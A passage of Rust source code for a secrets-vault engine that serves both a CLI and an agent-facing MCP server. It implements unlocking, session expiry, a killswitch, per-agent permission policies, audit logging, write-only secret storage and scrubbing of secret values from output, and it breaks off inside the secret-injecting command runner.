//! Vaultly Core Engine — single source of truth for all vault operations.
//! Both CLI and MCP server use this — same permissions, same audit, same security.

use std::fs;
use std::io::Write as _;
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::time::{Duration, Instant};

use base64::Engine as _;
use serde_json::{Map, Value};
use tokio::io::{AsyncRead, AsyncReadExt, AsyncWriteExt};
use tokio::process::Command as TokioCommand;

use crate::crypto::{derive_key, verify_password, SecretMeta};
use crate::deploy::{
    approved_target_script, discover_deployment_spec, extract_secret_names, is_migration_file,
    migration_safety_verdict, parse_d1_migration_query, patch_d1_database_id, pending_migrations,
    target_exec_allowed_keys_for, target_script_workdir, wrangler_d1_bindings,
    wrangler_r2_bindings, D1Preflight, DeploymentProvider, DeploymentResult, DeploymentTarget,
    TargetExecResult, TargetPreflight, APPROVED_TARGET_SCRIPTS,
};
use crate::error::{Result, VaultError};
use crate::policy::{CallerContext, Operation, PolicyEngine};
use crate::scrubber::scrub_output;
use crate::vault::VaultStore;
use zeroize::{Zeroize, Zeroizing};

/// Serialize resource provisioning within a process so two concurrent deploys
/// cannot both create the same D1/R2 resource or race on config patching.
static PROVISION_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

/// Cross-process provisioning lock. Held on a persistent file in the vault
/// store so two Vaultly processes cannot create the same D1/R2 resource.
#[cfg(unix)]
fn acquire_provision_lock(store: &crate::vault::VaultStore) -> Result<std::fs::File> {
    use std::os::unix::fs::OpenOptionsExt;
    use std::os::unix::io::AsRawFd;
    let path = store.dir().join(".provision.lock");
    let file = std::fs::OpenOptions::new()
        .create(true)
        .write(true)
        .truncate(false)
        .mode(0o600)
        .open(&path)
        .map_err(|e| VaultError::Policy(format!("cannot open provision lock: {e}")))?;
    // Blocking is intentional: provisioning is rare and correctness matters.
    if unsafe { libc::flock(file.as_raw_fd(), libc::LOCK_EX) } != 0 {
        return Err(VaultError::Policy(format!(
            "cannot acquire provision lock: {}",
            std::io::Error::last_os_error()
        )));
    }
    Ok(file)
}

#[cfg(not(unix))]
fn acquire_provision_lock(_store: &crate::vault::VaultStore) -> Result<()> {
    Ok(())
}

pub const MAX_BUFFER: usize = 5 * 1024 * 1024; // 5MB output cap per stream
pub const DEFAULT_TIMEOUT_MS: u64 = 300_000; // 5 minutes
pub const DEFAULT_SESSION_TTL_MINUTES: u64 = 60; // engine default; MCP passes 120

/// Budget (chars) for failure output surfaced to agents per stream.
/// Deployment subprocess output is already secret-scrubbed by
/// `run_with_secrets` (build output never receives credentials), so the tail
/// is safe to show. Agents cannot diagnose guard refusals from an exit code
/// alone; without the tail every failure needs a human to re-run it.
pub const FAILURE_OUTPUT_CHARS: usize = 2000;

/// Last-`max` chars of trimmed output; empty when there is nothing to show.
fn output_tail(output: &str, max: usize) -> String {
    let trimmed = output.trim();
    if trimmed.is_empty() {
        return String::new();
    }
    let chars: Vec<char> = trimmed.chars().collect();
    if chars.len() > max {
        chars[chars.len() - max..].iter().collect()
    } else {
        trimmed.to_string()
    }
}

/// Atomically replace a text file without following a pre-existing symlink.
fn atomic_write_text(path: &Path, text: &str) -> Result<()> {
    let tmp = path.with_extension(format!("vaultly-tmp-{}", std::process::id()));
    let mut options = std::fs::OpenOptions::new();
    options.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.mode(0o600);
    }
    let result = (|| -> Result<()> {
        let mut file = options.open(&tmp).map_err(|e| {
            VaultError::Policy(format!(
                "cannot create temporary file '{}': {e}",
                tmp.display()
            ))
        })?;
        file.write_all(text.as_bytes()).map_err(|e| {
            VaultError::Policy(format!(
                "cannot write temporary file '{}': {e}",
                tmp.display()
            ))
        })?;
        file.sync_all().map_err(|e| {
            VaultError::Policy(format!(
                "cannot sync temporary file '{}': {e}",
                tmp.display()
            ))
        })?;
        drop(file);
        std::fs::rename(&tmp, path)
            .map_err(|e| VaultError::Policy(format!("cannot replace '{}': {e}", path.display())))?;
        Ok(())
    })();
    if result.is_err() {
        let _ = std::fs::remove_file(&tmp);
    }
    result
}

/// Recursively redact JSON string values. Scrubbing serialized JSON as plain
/// text can break JSON syntax and previously fell back to the original,
/// unscrubbed response; redacting decoded strings is fail-closed.
fn scrub_json(value: &Value, secret_values: &[&str]) -> Value {
    match value {
        Value::String(text) => Value::String(scrub_output(text, secret_values)),
        Value::Array(items) => {
            Value::Array(items.iter().map(|v| scrub_json(v, secret_values)).collect())
        }
        Value::Object(map) => Value::Object(
            map.iter()
                .map(|(k, v)| (k.clone(), scrub_json(v, secret_values)))
                .collect(),
        ),
        _ => value.clone(),
    }
}

/// Combine scrubbed stdout/stderr tails for agent-facing failure errors.
/// Callers must only pass output that is already secret-scrubbed (or never
/// contained credentials, e.g. credential-free builds).
fn failure_output_detail(stdout: &str, stderr: &str) -> String {
    let mut parts = Vec::new();
    let err = output_tail(stderr, FAILURE_OUTPUT_CHARS);
    if !err.is_empty() {
        parts.push(format!("stderr: {err}"));
    }
    let out = output_tail(stdout, FAILURE_OUTPUT_CHARS);
    if !out.is_empty() {
        parts.push(format!("stdout: {out}"));
    }
    if parts.is_empty() {
        "No output returned".to_string()
    } else {
        parts.join("\n")
    }
}

// Every Unix child starts its own process group. Kill remaining descendants
// when the invocation ends or is cancelled, including holders of output pipes.
#[cfg(unix)]
struct CommandGroup(i32);

#[cfg(unix)]
impl Drop for CommandGroup {
    fn drop(&mut self) {
        if self.0 > 0 {
            // SAFETY: this positive PID identifies the group created for our
            // child; the negative argument targets that group only.
            unsafe {
                libc::kill(-self.0, libc::SIGKILL);
            }
        }
    }
}

/// Options for [`VaultEngine::run`] / [`VaultEngine::run_command`].
/// `None` fields preserve the "inject everything / use default" semantics.
#[derive(Debug, Clone, Default)]
pub struct RunOptions<'a> {
    pub cwd: Option<&'a str>,
    pub timeout_ms: Option<u64>,
    pub allowed_keys: Option<&'a [String]>,
}

#[derive(Debug, Clone)]
pub struct RunResult {
    pub stdout: String,
    pub stderr: String,
    pub code: i32,
    pub secrets_injected: Vec<String>,
    pub scrubbed: bool,
}

#[derive(Debug, Clone)]
pub struct ApiResult {
    pub status: u16,
    pub data: Value,
}
/// Agent-safe summary of a vault that holds Cloudflare credentials.
/// Deliberately NO secret values — only the vault name, auth method, and
/// whether an account ID is present.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct CfAccountInfo {
    pub vault: String,
    /// "token", "email+key", or "partial" (incomplete credential set).
    pub auth: String,
    pub has_account_id: bool,
    /// Optional human-readable alias (set via cf_account_label).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub label: Option<String>,
    /// Whether the current agent may perform Cloudflare API calls on this vault.
    pub cf_api: bool,
    /// Whether the current agent may deploy (run) on this vault.
    pub deploy: bool,
}
/// Per-account live health result (from a Cloudflare verify call).
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct CfAccountHealth {
    pub vault: String,
    pub ok: bool,
    pub message: String,
}
/// Agent-safe inventory entry for a D1 database, R2 bucket, or KV namespace:
/// the resource name and its non-secret id. Never any stored value.
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct StorageResource {
    pub name: String,
    pub id: String,
}

#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct AuditEntry {
    pub ts: String,
    pub action: String,
    pub detail: String,
    pub caller: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub agent: Option<String>,
}

pub struct VaultEngine {
    key: Option<Zeroizing<Vec<u8>>>,
    store: VaultStore,
    /// Only the default user vault may control the user's Keychain entry.
    /// Explicit test/custom stores must never clear the real Keychain.
    manages_keychain: bool,
    policy: PolicyEngine,
    unlocked_at: Option<Instant>,
    session_ttl: Duration,
    /// Idle auto-lock: wipe the key after this much inactivity (`None` =
    /// disabled; session TTL still applies). Read from config at unlock time.
    auto_lock: Option<Duration>,
    /// Last successful operation time, for idle auto-lock.
    last_activity: Instant,
    /// Cloudflare API base URL. Overridable for tests.
    pub cf_base: String,
    /// Vercel API base URL. Overridable for tests.
    pub vercel_base: String,
}

impl Drop for VaultEngine {
    /// Defensive wipe: zero the master key buffer even if `lock` was never
    /// called (e.g. the process is dropping the engine without an explicit lock).
    fn drop(&mut self) {
        self.zero_key();
    }
}

impl VaultEngine {
    pub fn new(session_ttl_minutes: Option<u64>) -> Self {
        Self {
            key: None,
            store: VaultStore::new(),
            manages_keychain: true,
            policy: PolicyEngine::new(),
            unlocked_at: None,
            session_ttl: Duration::from_secs(
                (session_ttl_minutes.unwrap_or(DEFAULT_SESSION_TTL_MINUTES)) * 60,
            ),
            auto_lock: None,
            last_activity: Instant::now(),
            cf_base: "https://api.cloudflare.com/client/v4".to_string(),
            vercel_base: "https://api.vercel.com".to_string(),
        }
    }

    /// Explicit store directory (tests). Bypasses VAULTLY_DIR.
    pub fn with_dir(session_ttl_minutes: Option<u64>, dir: PathBuf) -> Self {
        let mut engine = Self::new(session_ttl_minutes);
        engine.store = VaultStore::with_dir(dir);
        engine.manages_keychain = false;
        engine
    }

    pub fn store(&self) -> &VaultStore {
        &self.store
    }

    // ─── Lifecycle ────────────────────────────────────────

    pub fn is_initialized(&self) -> bool {
        self.store.is_initialized()
    }

    pub fn is_unlocked(&mut self) -> bool {
        if self.key.is_none() {
            return false;
        }
        // Check TTL
        if let Some(at) = self.unlocked_at {
            if at.elapsed() > self.session_ttl {
                self.lock(None);
                return false;
            }
        }
        true
    }

    pub fn session_expires_in(&self) -> u64 {
        match self.unlocked_at {
            Some(at) => {
                let elapsed = at.elapsed();
                if elapsed >= self.session_ttl {
                    0
                } else {
                    (self.session_ttl - elapsed).as_secs()
                }
            }
            None => 0,
        }
    }

    pub fn unlock(&mut self, password: &str) -> Result<()> {
        // Verify the password before clearing a killswitch. A failed unlock
        // must never disable the emergency lock.
        let key = self.store.unlock(password)?;
        if self.store.is_killed() {
            self.store.clear_killed()?; // intentional, verified re-open
        }
        self.key = Some(key);
        self.unlocked_at = Some(Instant::now());
        self.last_activity = Instant::now();
        if let Ok(config) = self.store.load_config() {
            self.auto_lock = config
                .auto_lock_minutes
                .map(|m| Duration::from_secs(m * 60));
        }
        self.audit("UNLOCK", "Vault unlocked", None);
        Ok(())
    }

    /// Rotate the master password: re-encrypt every vault under a new key and
    /// keep this session alive with the new credential. Human-only at the CLI
    /// layer; there is deliberately no MCP tool for it.
    pub fn rekey(&mut self, old_password: &str, new_password: &str) -> Result<usize> {
        let count = self.store.rekey(old_password, new_password)?;
        let key = self.store.unlock(new_password)?;
        self.key = Some(key);
        self.unlocked_at = Some(Instant::now());
        self.last_activity = Instant::now();
        Ok(count)
    }

    /// Lock vault — wipe key from memory
    pub fn lock(&mut self, ctx: Option<&CallerContext>) {
        self.zero_key();
        self.audit("LOCK", "Vault locked", ctx);
    }

    /// Killswitch — emergency lock + clear all session data. Writes a
    /// persistent marker so a long-running MCP server (separate process) also
    /// refuses further operations until a fresh unlock clears it.
    pub fn kill(&mut self, ctx: Option<&CallerContext>) {
        self.lock(ctx);
        let _ = self.store.set_killed();
        let keychain_detail = if self.manages_keychain {
            match crate::keychain::delete_from_keychain_result() {
                Ok(()) => "keychain cleared".to_string(),
                Err(crate::keychain::KeychainError::Absent) => "no keychain entry".to_string(),
                Err(e) => format!("keychain clear failed: {e}"),
            }
        } else {
            "keychain untouched".to_string()
        };
        self.audit(
            "KILL",
            &format!("🚨 Killswitch activated — vault locked, {keychain_detail}"),
            ctx,
        );
    }

    /// Load agent policies from the `VAULTLY_AGENT_POLICY` env var (a path to
    /// a JSON policy file). Returns the number of agents registered, or `0`
    /// when the variable is unset or empty.
    pub fn load_policy_from_env(&mut self) -> Result<usize> {
        let path = match std::env::var("VAULTLY_AGENT_POLICY").ok() {
            Some(p) if !p.trim().is_empty() => p,
            _ => return Ok(0),
        };
        self.policy.load(path.trim())
    }

    /// Load owner-managed agent policies from `agent-policy.json` in the
    /// vault directory. This is the documented human grant mechanism: the
    /// owner writes per-agent operation allowlists here (e.g. granting
    /// `run` to an agent scoped to one vault) so approval-gated
    /// maintenance scripts (`migrate:apply --confirm APPLY`) work without
    /// threading policy through the environment.
    ///
    /// Returns the number of agents registered, or `0` when the file is
    /// absent. Fails closed on a group/other-writable file: an agent must
    /// not be able to widen its own permissions by editing the grant.
    pub fn load_default_policy_file(&mut self) -> Result<usize> {
        let path = self.store.dir().join("agent-policy.json");
        if !path.exists() {
            return Ok(0);
        }
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(&path)?.permissions().mode();
            if mode & 0o022 != 0 {
                return Err(VaultError::Policy(format!(
                    "refusing to load group/other-writable agent policy file '{}' (mode {:o}); fix with `chmod 600`",
                    path.display(),
                    mode & 0o777
                )));
            }
        }
        let path_str = path.to_str().ok_or_else(|| {
            VaultError::ConfigCorrupt("agent policy path is not valid UTF-8".to_string())
        })?;
        self.policy.load(path_str)
    }

    /// Replace the agent policy set programmatically (used by the REST edge
    /// and MCP server to apply role-based policies).
    pub fn set_agent_policies<I: IntoIterator<Item = crate::policy::AgentPolicy>>(
        &mut self,
        agents: I,
    ) {
        self.policy.set_agents(agents);
    }

    /// Agent-safe snapshot of the effective agent policies: names, op
    /// allowlists, vault/role scopes — never secret values.
    pub fn policy_info(&self) -> serde_json::Value {
        use crate::policy::{AllowedOperations, AllowedVaults};
        let summaries = self.policy.policy_summaries();
        let agents: Vec<serde_json::Value> = summaries
            .into_iter()
            .map(|p| {
                let ops = match &p.allowed_operations {
                    AllowedOperations::All => serde_json::Value::String("*".to_string()),
                    AllowedOperations::List(ops) => serde_json::Value::Array(
                        ops.iter()
                            .map(|o| serde_json::Value::String(o.as_str().to_string()))
                            .collect(),
                    ),
                };
                let vaults = match &p.allowed_vaults {
                    AllowedVaults::All => serde_json::Value::String("*".to_string()),
                    AllowedVaults::List(vs) => serde_json::Value::Array(
                        vs.iter()
                            .map(|v| serde_json::Value::String(v.clone()))
                            .collect(),
                    ),
                };
                serde_json::json!({
                    "name": p.name,
                    "allowed_vaults": vaults,
                    "allowed_operations": ops,
                    "roles": p.roles,
                    "vault_roles": p.vault_roles,
                    "max_ops_per_minute": p.max_ops_per_minute,
                    "allowed_sync_keys": p.allowed_sync_keys,
                    "allowed_sync_destinations": p.allowed_sync_destinations,
                })
            })
            .collect();
        serde_json::Value::Array(agents)
    }

    /// Read-only policy query for metadata tools that need to filter a
    /// pre-existing list (targets, audit lines) without performing an op.
    pub fn policy_allows(&self, ctx: &CallerContext, op: Operation, vault: &str) -> bool {
        self.policy.check(Some(ctx), op, vault).is_ok()
    }

    fn sync_target_allowed(
        &self,
        ctx: Option<&CallerContext>,
        key: &str,
        destination: &str,
    ) -> bool {
        self.policy.sync_target_allowed(ctx, key, destination)
    }

    /// Central gate applied at the start of every operation: refuse when a
    /// killswitch is set, enforce idle auto-lock, then check policy.
    fn op(&mut self, ctx: Option<&CallerContext>, op: Operation, vault: &str) -> Result<()> {
        if self.store.is_killed() {
            return Err(VaultError::Policy(
                "🚨 Killswitch active — vault operations disabled. Run 'vaultly unlock' to re-open.".to_string(),
            ));
        }
        self.enforce_auto_lock();
        self.last_activity = Instant::now();
        self.policy.check(ctx, op, vault)
    }

    /// Auto-lock: wipe the key if idle longer than the configured threshold.
    fn enforce_auto_lock(&mut self) {
        if self.key.is_none() {
            return;
        }
        if let Some(limit) = self.auto_lock {
            if self.last_activity.elapsed() >= limit {
                self.zero_key();
            }
        }
    }

    fn require_unlocked(&mut self) -> Result<&[u8]> {
        let expired = self
            .unlocked_at
            .map(|at| at.elapsed() > self.session_ttl)
            .unwrap_or(false);

        let unlocked = self.key.is_some() && !expired;

        if !unlocked {
            let was_unlocked = self.unlocked_at.is_some();
            if expired {
                // Zero the key on TTL expiry instead of leaving it in memory.
                self.zero_key();
            }
            return Err(if was_unlocked {
                VaultError::SessionExpired
            } else {
                VaultError::Locked
            });
        }
        Ok(self.key.as_ref().ok_or(VaultError::Locked)?)
    }

    /// Borrow-unlocked key copy wrapped in `Zeroizing` so each call-site copy
    /// is wiped when it drops. Store calls take `&[u8]` via deref coercion.
    fn require_unlocked_copy(&mut self) -> Result<Zeroizing<Vec<u8>>> {
        Ok(Zeroizing::new(self.require_unlocked()?.to_vec()))
    }

    /// Snapshot every stored credential value for the MCP response scrubber.
    /// This is an internal redaction input only; it is never serialized.
    pub fn all_secret_values(&mut self) -> Vec<String> {
        let Ok(key) = self.require_unlocked_copy() else {
            return Vec::new();
        };
        let mut values = Vec::new();
        for vault in self.store.list_vaults() {
            if let Ok(secrets) = self.store.get_secrets(&vault, &key) {
                values.extend(
                    secrets
                        .values()
                        .filter_map(Value::as_str)
                        .map(str::to_owned),
                );
            }
        }
        values
    }

    fn zero_key(&mut self) {
        if let Some(mut key) = self.key.take() {
            key.zeroize(); // wipe the key buffer before dropping
        }
        self.unlocked_at = None;
    }

    // ─── Vault Operations ─────────────────────────────────

    pub fn list_vaults(&mut self, ctx: Option<&CallerContext>) -> Result<Vec<String>> {
        self.op(ctx, Operation::List, "*")?;
        let vaults = self.store.list_vaults();
        self.audit("LIST_VAULTS", &format!("{} vaults", vaults.len()), ctx);
        Ok(vaults)
    }
    /// Agent-safe: which vaults hold Cloudflare credentials, and how they
    /// authenticate. Inspects key NAMES only — never secret values.
    pub fn list_cf_accounts(&mut self, ctx: Option<&CallerContext>) -> Result<Vec<CfAccountInfo>> {
        let mut accounts = Vec::new();
        for vault in self.list_vaults(ctx)? {
            // Skip vaults this agent isn't allowed to read keys from, so a
            // scoped agent still gets a usable (filtered) account list.
            if self.policy.check(ctx, Operation::ReadKeys, &vault).is_err() {
                continue;
            }
            let keys = match self.list_keys(&vault, ctx) {
                Ok(k) => k,
                Err(_) => continue,
            };
            let has_token = keys.iter().any(|k| k == "CLOUDFLARE_API_TOKEN");
            let has_email = keys.iter().any(|k| k == "CLOUDFLARE_EMAIL");
            let has_key = keys.iter().any(|k| k == "CLOUDFLARE_API_KEY");
            let has_account_id = keys.iter().any(|k| k == "CLOUDFLARE_ACCOUNT_ID");
            if !has_token && !has_email && !has_key && !has_account_id {
                continue;
            }
            let auth = if has_token {
                "token".to_string()
            } else if has_email && has_key {
                "email+key".to_string()
            } else {
                "partial".to_string()
            };
            let label = self.store.get_vault_label(&vault).unwrap_or(None);
            let cf_api = self.policy.check(ctx, Operation::CfApi, &vault).is_ok();
            let deploy = self.policy.check(ctx, Operation::Deploy, &vault).is_ok();
            accounts.push(CfAccountInfo {
                vault,
                auth,
                has_account_id,
                label,
                cf_api,
                deploy,
            });
        }
        accounts.sort_by(|a, b| a.vault.cmp(&b.vault));
        self.audit(
            "CF_ACCOUNTS",
            &format!("{} Cloudflare accounts", accounts.len()),
            ctx,
        );
        Ok(accounts)
    }
    /// Live health for every Cloudflare account the current agent may use.
    /// Verifies each token/credential against the Cloudflare API. Agent-safe —
    /// returns only a boolean + message, never a credential value.
    pub async fn cf_accounts_health(
        &mut self,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<CfAccountHealth>> {
        let accounts = self.list_cf_accounts(ctx)?;
        let mut out = Vec::new();
        for a in accounts {
            if !a.cf_api {
                out.push(CfAccountHealth {
                    vault: a.vault,
                    ok: false,
                    message: "not permitted for this agent".to_string(),
                });
                continue;
            }
            match self.health_check(&a.vault, ctx).await {
                Ok((ok, msg)) => out.push(CfAccountHealth {
                    vault: a.vault,
                    ok,
                    message: msg,
                }),
                Err(e) => out.push(CfAccountHealth {
                    vault: a.vault,
                    ok: false,
                    message: e.to_string(),
                }),
            }
        }
        Ok(out)
    }

    /// Get a vault's human-readable label (agent-safe — non-secret).
    pub fn get_account_label(
        &mut self,
        vault_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Option<String>> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        self.store.get_vault_label(vault_name)
    }

    /// Set or clear a vault's human-readable label (used as a Cloudflare
    /// account alias). `None` clears. Agent-safe — non-secret.
    pub fn set_account_label(
        &mut self,
        vault_name: &str,
        label: Option<&str>,
        ctx: Option<&CallerContext>,
    ) -> Result<()> {
        self.op(ctx, Operation::Write, vault_name)?;
        self.store
            .set_vault_label(vault_name, label.map(|s| s.to_string()))?;
        self.audit(
            "CF_ACCOUNT_LABEL",
            &format!("{}/{}", vault_name, label.unwrap_or("(cleared)")),
            ctx,
        );
        Ok(())
    }

    pub fn list_keys(
        &mut self,
        vault_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<String>> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let keys = self.store.list_keys(vault_name, &key)?;
        self.audit(
            "LIST_KEYS",
            &format!("{}: {} keys", vault_name, keys.len()),
            ctx,
        );
        Ok(keys)
    }

    /// WRITE-ONLY: store a secret. Cannot read back (for agents).
    pub fn add_secret(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        value: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<()> {
        self.add_secret_with_expiry(vault_name, secret_key, value, None, ctx)
    }

    /// WRITE-ONLY: store a secret with an optional expiry (RFC 3339). Same
    /// agent-safety as `add_secret` — the value is never readable.
    pub fn add_secret_with_expiry(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        value: &str,
        expires_at: Option<&str>,
        ctx: Option<&CallerContext>,
    ) -> Result<()> {
        self.op(ctx, Operation::Write, vault_name)?;
        let key = self.require_unlocked_copy()?;
        self.store
            .set_secret_ex(vault_name, secret_key, value, expires_at, &key)?;
        self.audit(
            "ADD",
            &format!("{}/{} (value hidden)", vault_name, secret_key),
            ctx,
        );
        Ok(())
    }

    /// Agent-safe per-key metadata (timestamps + expiry) — NO values.
    pub fn list_keys_meta(
        &mut self,
        vault_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<SecretMeta>> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let meta = self.store.get_secret_meta(vault_name, &key)?;
        let mut list: Vec<SecretMeta> = meta.into_values().collect();
        list.sort_by(|a, b| a.key.cmp(&b.key));
        self.audit(
            "LIST_KEYS_META",
            &format!("{}: {} keys", vault_name, list.len()),
            ctx,
        );
        Ok(list)
    }

    /// Meta for a single secret (timestamps + expiry, no value).
    pub fn secret_meta(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<SecretMeta> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let meta = self.store.get_secret_meta(vault_name, &key)?;
        meta.get(secret_key).cloned().ok_or_else(|| {
            VaultError::SecretNotFound(secret_key.to_string(), vault_name.to_string())
        })
    }

    /// Agent-safe: the names of secrets in `vault` that have expired (empty if
    /// none). Used by `rotate --expired` and to refuse `run` on expired
    /// secrets — never returns values.
    pub fn expired_keys(
        &mut self,
        vault_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<String>> {
        let meta = self.list_keys_meta(vault_name, ctx)?;
        Ok(meta
            .into_iter()
            .filter(|m| m.expired)
            .map(|m| m.key)
            .collect())
    }

    /// Agent-safe version history (timestamps + version index, no values).
    pub fn secret_history(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<SecretMeta>> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let history = self
            .store
            .get_secret_history(vault_name, secret_key, &key)?;
        let now = chrono::Utc::now();
        Ok(history
            .iter()
            .enumerate()
            .map(|(i, e)| {
                // Reuse SecretMeta shape; key carries version index.
                SecretMeta {
                    key: format!("v{}", i),
                    created_at: e.created_at.clone(),
                    updated_at: e.updated_at.clone(),
                    expires_at: e.expires_at.clone(),
                    expired: e.is_expired(&now),
                    unknown_timestamps: e.created_at.is_empty(),
                }
            })
            .collect())
    }

    /// Restore a previous version (by 0-based index) as the current value.
    /// Returns true if restored. Audited; never returns the value.
    pub fn rollback_secret(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        version: usize,
        ctx: Option<&CallerContext>,
    ) -> Result<bool> {
        self.op(ctx, Operation::Write, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let restored = self
            .store
            .restore_secret_version(vault_name, secret_key, version, &key)?;
        if restored {
            self.audit(
                "ROLLBACK",
                &format!("{}/{} version={}", vault_name, secret_key, version),
                ctx,
            );
        }
        Ok(restored)
    }

    /// List trashed secrets (metadata only, no values).
    pub fn list_trash(
        &mut self,
        vault_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<crate::vault::TrashEntry>> {
        self.op(ctx, Operation::ReadKeys, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let items = self.store.list_trash(vault_name, &key)?;
        self.audit(
            "LIST_TRASH",
            &format!("{}: {} items", vault_name, items.len()),
            ctx,
        );
        Ok(items)
    }

    /// Restore a trashed secret by key.
    pub fn restore_trash(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<bool> {
        self.op(ctx, Operation::Write, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let restored = self.store.restore_trash(vault_name, secret_key, &key)?;
        if restored {
            self.audit(
                "RESTORE_TRASH",
                &format!("{}/{}", vault_name, secret_key),
                ctx,
            );
        }
        Ok(restored)
    }

    /// Purge all trashed secrets for a vault.
    pub fn purge_trash(&mut self, vault_name: &str, ctx: Option<&CallerContext>) -> Result<bool> {
        self.op(ctx, Operation::Delete, vault_name)?;
        let purged = self.store.purge_trash(vault_name)?;
        if purged {
            self.audit("PURGE_TRASH", vault_name, ctx);
        }
        Ok(purged)
    }

    pub fn delete_secret(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<bool> {
        self.op(ctx, Operation::Delete, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let deleted = self.store.delete_secret(vault_name, secret_key, &key)?;
        self.audit(
            "DELETE",
            &format!("{}/{} success={}", vault_name, secret_key, deleted),
            ctx,
        );
        Ok(deleted)
    }

    pub fn delete_vault(&mut self, vault_name: &str, ctx: Option<&CallerContext>) -> Result<bool> {
        self.op(ctx, Operation::DeleteVault, vault_name)?;
        let deleted = self.store.delete_vault(vault_name)?;
        self.audit(
            "DELETE_VAULT",
            &format!("{} success={}", vault_name, deleted),
            ctx,
        );
        Ok(deleted)
    }

    /// Read a raw secret value. Human-only — agents are blocked by policy (read_value).
    pub fn get_secret_value(
        &mut self,
        vault_name: &str,
        secret_key: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<String> {
        self.op(ctx, Operation::ReadValue, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let value = self.store.get_secret(vault_name, secret_key, &key)?;
        match value {
            Some(v) => {
                self.audit("GET", &format!("{}/{}", vault_name, secret_key), ctx);
                Ok(v)
            }
            None => Err(VaultError::SecretNotFound(
                secret_key.to_string(),
                vault_name.to_string(),
            )),
        }
    }

    pub fn import_secrets(
        &mut self,
        vault_name: &str,
        entries: &Map<String, Value>,
        ctx: Option<&CallerContext>,
    ) -> Result<usize> {
        self.op(ctx, Operation::Write, vault_name)?;
        let key = self.require_unlocked_copy()?;
        let count = self.store.import_secrets(vault_name, entries, &key)?;
        self.audit("IMPORT", &format!("{}: {} secrets", vault_name, count), ctx);
        Ok(count)
    }

    /// Read all secret values (human-only — agents are blocked by read_value policy).
    pub fn get_secrets(
        &mut self,
        vault_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Map<String, Value>> {
        self.op(ctx, Operation::ReadValue, vault_name)?;
        self.read_secrets(vault_name)
    }

    /// Internal: read secrets for injection/CF calls.
    /// No read_value check — callers (run, cf_api, ...) already gate on their
    /// own policy operation, and agents are allowed to use values downstream.
    fn read_secrets(&mut self, vault_name: &str) -> Result<Map<String, Value>> {
        let key = self.require_unlocked_copy()?;
        self.store.get_secrets(vault_name, &key)
    }

    /// Expiry is checked for direct brokerage too, not only for generic
    /// subprocess injection. Any expired credential in `keys` that is actually
    /// present in the vault fails the operation before a request is made.
    fn reject_expired_keys(
        &mut self,
        vault_name: &str,
        secrets: &Map<String, Value>,
        keys: &[&str],
    ) -> Result<()> {
        let key = self.require_unlocked_copy()?;
        let meta = self.store.get_secret_meta(vault_name, &key)?;
        let expired = meta.iter().any(|(name, m)| {
            m.expired && keys.contains(&name.as_str()) && secrets.contains_key(name)
        });
        if expired {
            return Err(VaultError::Policy(
                "An approved credential has expired".into(),
            ));
        }
        Ok(())
    }

    // ─── Command Execution (with scrubbing) ───────────────

    pub async fn run(
        &mut self,
        vault_name: &str,
        command: &str,
        args: &[String],
        opts: &RunOptions<'_>,
        ctx: Option<&CallerContext>,
    ) -> Result<RunResult> {
        self.op(ctx, Operation::Run, vault_name)?;

        self.run_with_secrets(vault_name, command, args, opts, ctx, "RUN")
            .await
    }

    /// Run a command with an explicit secret allowlist after the caller has
    /// already authorized a higher-level operation such as deployment. This
    /// deliberately does not grant the generic `run` operation: validated
    /// deployment targets need a scoped subprocess without turning the agent
    /// interface into arbitrary command execution.
    async fn run_with_secrets(
        &mut self,
        vault_name: &str,
        command: &str,
        args: &[String],
        opts: &RunOptions<'_>,
        ctx: Option<&CallerContext>,
        audit_action: &str,
    ) -> Result<RunResult> {
        let vault_exists = self.store.vault_exists(vault_name)?;
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(
            vault_name,
            &secrets,
            &[
                "CLOUDFLARE_API_TOKEN",
                "CLOUDFLARE_EMAIL",
                "CLOUDFLARE_API_KEY",
